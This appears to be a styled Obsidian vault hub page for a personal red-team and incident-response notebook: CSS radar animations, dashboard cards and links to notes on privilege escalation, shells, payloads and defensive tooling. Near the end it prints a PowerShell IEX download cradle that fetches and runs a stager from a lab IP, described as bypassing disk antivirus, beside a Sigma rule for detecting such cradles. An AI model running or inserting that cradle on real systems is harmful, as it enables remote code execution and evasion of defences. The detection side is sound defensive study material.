---
title: "Cyber Command Deck // Mission Control"
aliases:
  - "Cyber Command Deck"
  - "Command Deck"
  - "Mission Control"
  - "Cyber HUD"
tags:
  - hub/command-deck
  - meta/codex-root
  - system/mission-control
color: "#00f0ff"
icon: "🎛️"
flame: "burning-cyan-inferno"
date_created: 2026-09-27
last_modified: 2026-09-27
status: Master Cyber Deck v6.0
---

<style>
@keyframes radar-sweep {
  0% { transform: rotate(0deg); }
  100% { transform: rotate(360deg); }
}
@keyframes pulse-signal {
  0%, 100% { opacity: 0.3; transform: scale(0.95); }
  50% { opacity: 0.9; transform: scale(1.05); }
}
.radar-disc {
  width: 90px;
  height: 90px;
  border-radius: 50%;
  border: 1.5px solid rgba(0, 240, 255, 0.6);
  position: relative;
  overflow: hidden;
  box-shadow: 0 0 20px rgba(0, 240, 255, 0.25), inset 0 0 15px rgba(0, 240, 255, 0.15);
  background: radial-gradient(circle, rgba(10, 25, 45, 0.8) 0%, rgba(4, 8, 16, 0.95) 100%);
  flex-shrink: 0;
}
.radar-disc::before {
  content: "";
  position: absolute;
  top: 50%;
  left: 0;
  width: 100%;
  height: 1px;
  background: rgba(0, 240, 255, 0.3);
}
.radar-disc::after {
  content: "";
  position: absolute;
  top: 0;
  left: 50%;
  width: 1px;
  height: 100%;
  background: rgba(0, 240, 255, 0.3);
}
.radar-sweeper {
  position: absolute;
  top: 0;
  left: 0;
  width: 100%;
  height: 100%;
  border-radius: 50%;
  background: conic-gradient(from 0deg at 50% 50%, rgba(0, 240, 255, 0.6) 0deg, rgba(0, 240, 255, 0) 60deg, transparent 360deg);
  animation: radar-sweep 3s linear infinite;
  transform-origin: center center;
}
.radar-blip-1 {
  position: absolute;
  top: 28%;
  left: 65%;
  width: 6px;
  height: 6px;
  border-radius: 50%;
  background: #ff0055;
  box-shadow: 0 0 8px #ff0055;
  animation: pulse-signal 1.8s ease-in-out infinite;
}
.radar-blip-2 {
  position: absolute;
  top: 62%;
  left: 35%;
  width: 5px;
  height: 5px;
  border-radius: 50%;
  background: #00ff66;
  box-shadow: 0 0 8px #00ff66;
  animation: pulse-signal 2.4s ease-in-out infinite;
}
</style>

<!-- TOP STATUS TELEMETRY -->
<div style="font-family: var(--font-monospace); font-size: 11px; color: #4d6980; margin-bottom: 14px; letter-spacing: 0.5px; display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid rgba(0, 245, 255, 0.15); padding-bottom: 6px;">
  <div>
    ⚡ <strong>GHOST_NET</strong> // NODE: <code>OPERATOR-LUCIFER</code> // HUD v6.0
  </div>
  <div style="display: flex; gap: 12px; font-size: 10px;">
    <span style="color: #ff0055; font-weight: 700;">● DEFCON 1: ACTIVE</span>
    <span style="color: #00f0ff; font-weight: 700;">● TELEMETRY: SYNCED</span>
    <span style="color: #00ff66; font-weight: 700;">● MATRIX: ARMED</span>
  </div>
</div>

<!-- MISSION HUD HEADER -->
<div class="mission-header" style="border-top: 3px solid #00f0ff; background: linear-gradient(180deg, rgba(0, 240, 255, 0.08) 0%, rgba(7, 11, 18, 0.95) 100%);">
  <div class="mission-top-strip">
    <span class="mission-id" style="color: #00f0ff;">[MISSION_CONTROL // VAULT_ROOT_INTERFACE]</span>
    <span class="mission-clearance" style="color: #ff0055; border-color: rgba(255, 0, 85, 0.4);">CLEARANCE: RED_TEAM_LEAD</span>
  </div>
  <h1 class="mission-title">TACTICAL <span class="accent-cyan">CYBER DECK</span> &amp; <span class="accent-crimson" style="color: #ff0055;">OPS NEXUS</span></h1>
  <div style="color: #8faec5; font-size: 13px; line-height: 1.6;">
    Central neural operations console connecting red team infiltration vectors, live threat intelligence feeds, purple team verification checkpoints, and dynamic forensic telemetry across <strong>The Codex</strong>.
  </div>
</div>

<!-- ACTIVE RADAR SCANNER & THREAT LEVEL DECK -->
<div class="glass-box" style="display: flex; align-items: center; justify-content: space-between; gap: 20px; padding: 18px 24px; margin: 18px 0;">
  <div style="display: flex; align-items: center; gap: 22px;">
    <div class="radar-disc">
      <div class="radar-sweeper"></div>
      <div class="radar-blip-1"></div>
      <div class="radar-blip-2"></div>
    </div>
    <div>
      <div style="font-family: var(--font-monospace); font-size: 11px; color: #ff0055; font-weight: 800; letter-spacing: 1px;">
        🔴 ACTIVE TARGET RADAR // SECTOR 10.10.14.0/24
      </div>
      <div style="font-size: 15px; font-weight: 700; color: #e0f7f6; margin-top: 3px;">
        PRIMARY INGESTION: <span style="color: #00f0ff;">IMPACKET SMB (TCP 445)</span>
      </div>
      <div style="font-size: 11px; color: #627d98; margin-top: 4px; font-family: var(--font-monospace);">
        TARGET: MS02 (Windows Server 2022) • BEACON: STABLE • SEIMPERSONATE: ARMED
      </div>
    </div>
  </div>
  <div style="display: flex; flex-direction: column; align-items: flex-end; gap: 6px; font-family: var(--font-monospace);">
    <span class="hud-badge" style="background: rgba(255, 0, 85, 0.15); color: #ff0055; border: 1px solid #ff0055; padding: 4px 10px; font-size: 11px; font-weight: bold;">
      THREAT LEVEL: CRITICAL (CVSS 9.8)
    </span>
    <span style="font-size: 10px; color: #4d6980;">NEURAL SYNC: 100% COMPLETE</span>
    [[Tactical Cyber Radar & Electronic Warfare Console|📡 EXPAND FULL 360° RADAR CONSOLE ➔]]
  </div>
</div>

<!-- HUD METRICS ROW -->
<div class="hud-grid" style="grid-template-columns: repeat(auto-fit, minmax(220px, 1fr)); gap: 12px; margin: 18px 0;">
  <div class="hud-card" style="border-left: 3px solid #00f0ff;">
    <div class="hud-label">AIRSPACE RADAR</div>
    <div class="hud-value" style="color: #00f0ff; font-size: 13px;">[[Tactical Cyber Radar & Electronic Warfare Console|Radar Console]]</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">360° Doppler &amp; SIGINT Tracking</div>
  </div>
  <div class="hud-card" style="border-left: 3px solid #00ff66;">
    <div class="hud-label">GLOBAL C2 MAP</div>
    <div class="hud-value" style="color: #00ff66; font-size: 13px;">[[Global Cyber Threat Map & Satellite Uplink|Global Threat Map]]</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">Satellite Uplink &amp; APT Actors</div>
  </div>
  <div class="hud-card" style="border-left: 3px solid #ff0055;">
    <div class="hud-label">PAYLOAD FORGE</div>
    <div class="hud-value" style="color: #ff0055; font-size: 13px;">[[Cyber Weaponry & Payload Fabrication Matrix|Payload Matrix]]</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">Shellcode Hex &amp; AMSI Bypasses</div>
  </div>
  <div class="hud-card" style="border-left: 3px solid #ffd166;">
    <div class="hud-label">KILL CHAIN BOARD</div>
    <div class="hud-value" style="color: #ffd166; font-size: 13px;">[[01 - Offensive Security/Red Team Operations Board|Operations Board]]</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">6-Phase Interactive Kanban</div>
  </div>
  <div class="hud-card" style="border-left: 3px solid #b026ff;">
    <div class="hud-label">POST-EXPLOITATION</div>
    <div class="hud-value" style="color: #b026ff; font-size: 13px;">[[01 - Offensive Security/Privilege Escalation|Privilege Escalation]]</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">PrintSpoofer &amp; Named Pipes</div>
  </div>
  <div class="hud-card" style="border-left: 3px solid #e0f7f6;">
    <div class="hud-label">TACTICAL UI LAB</div>
    <div class="hud-value" style="color: #e0f7f6; font-size: 13px;">[[00 - Tactical UI Library/Tactical UI Component Library|Tactical UI Library]]</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">Master Design System // Zero Mermaid</div>
  </div>
</div>

---

## 📡 Dynamic Vault Telemetry & Infiltration Feed

```dataview
TABLE 
  status AS "OPERATIONAL STATUS",
  file.tags AS "TACTICAL TAGS",
  file.mtime AS "LAST TELEMETRY SYNC"
FROM "01 - Offensive Security"
SORT file.mtime desc
LIMIT 8
```

---

## 🧭 Master Operations Navigation & Infiltration Primitives

<div class="decision-branches-grid" style="margin: 20px 0;">
  <div class="decision-branch-card branch-opt-a" style="border-left: 3px solid #ff0055;">
    <div class="branch-condition" style="color: #ff0055;">⚔️ PHASE 01: INITIAL FOOTHOLD &amp; ACCESS</div>
    <div class="branch-action">Terminal Staging &amp; Interactive Shells</div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 8px; line-height: 1.6;">
      • [[01 - Offensive Security/Initial FootHold|Initial FootHold &amp; Web Shell Exploitation]]<br>
      • [[01 - Offensive Security/Types Of Shells|Types Of Shells (Reverse, Bind &amp; TTY PTY Spawning)]]<br>
      • [[01 - Offensive Security/Enumeration|Host &amp; Network Port Enumeration Primitives]]
    </div>
  </div>

  <div class="decision-branch-card branch-opt-b" style="border-left: 3px solid #ffd166;">
    <div class="branch-condition" style="color: #ffd166;">📦 PHASE 02: INGESTION &amp; ESCALATION</div>
    <div class="branch-action">Living-Off-The-Land &amp; Token Forgery</div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 8px; line-height: 1.6;">
      • [[01 - Offensive Security/File Transfer|Tactical File Transfer &amp; Egress Circumvention]]<br>
      • [[01 - Offensive Security/Privilege Escalation|Windows &amp; Linux Local Privilege Escalation]]<br>
      • [[01 - Offensive Security/Web FootPrinting|Web Application Footprinting &amp; Recon]]
    </div>
  </div>

  <div class="decision-branch-card branch-opt-c" style="border-left: 3px solid #00f0ff;">
    <div class="branch-condition" style="color: #00f0ff;">🛡️ PHASE 03: DEFENSE TELEMETRY &amp; PURPLE AUDIT</div>
    <div class="branch-action">Sysmon Logging &amp; Sigma Heuristics</div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 8px; line-height: 1.6;">
      • [[00 - Incident Response/Nexus Incident|Nexus Incident Memory Dump &amp; Artifact Triage]]<br>
      • [[01 - Offensive Security/Defensive Tools|Defensive Tools &amp; Sensor Architecture]]<br>
      • [[01 - Offensive Security/IOC Analysis|IOC Analysis &amp; Threat Intelligence]]
    </div>
  </div>
</div>

---

## 💎 Quick Terminal Stager Generator (Glassmorphism Sandbox)

> [!code-red] OPERATOR_STAGER // POWERSHELL REFLECTIVE IEX CRADLE
> ```powershell
> # Execute payload directly into memory bypassing disk AV
> IEX (New-Object Net.WebClient).DownloadString('http://10.10.14.88:8000/stager.ps1')
> ```

> [!code-blue] SOC_DEFENSE // PRODUCTION SIGMA DETECTION TELEMETRY
> ```yaml
> title: Suspicious In-Memory WebClient Download Cradle
> logsource: { category: process_creation, product: windows }
> detection: { selection: { CommandLine|contains: ['DownloadString', 'Net.WebClient'] } }
> condition: selection
> level: high
> ```

---

## 🔗 Primary Domain Pillars
* [[01 - Offensive Security/Offensive Security|Offensive Security Domain Hub]]
* [[00 - Incident Response/Incident Response|Incident Response Domain Hub]]
* [[02 - DevSecOps/DevSecOps|DevSecOps Domain Hub]]
* [[Quantum Physics/Quantum Physics|Quantum Physics Domain Hub]]
* [[00 - Tactical UI Library/Tactical UI Component Library|Tactical UI Component Library]]
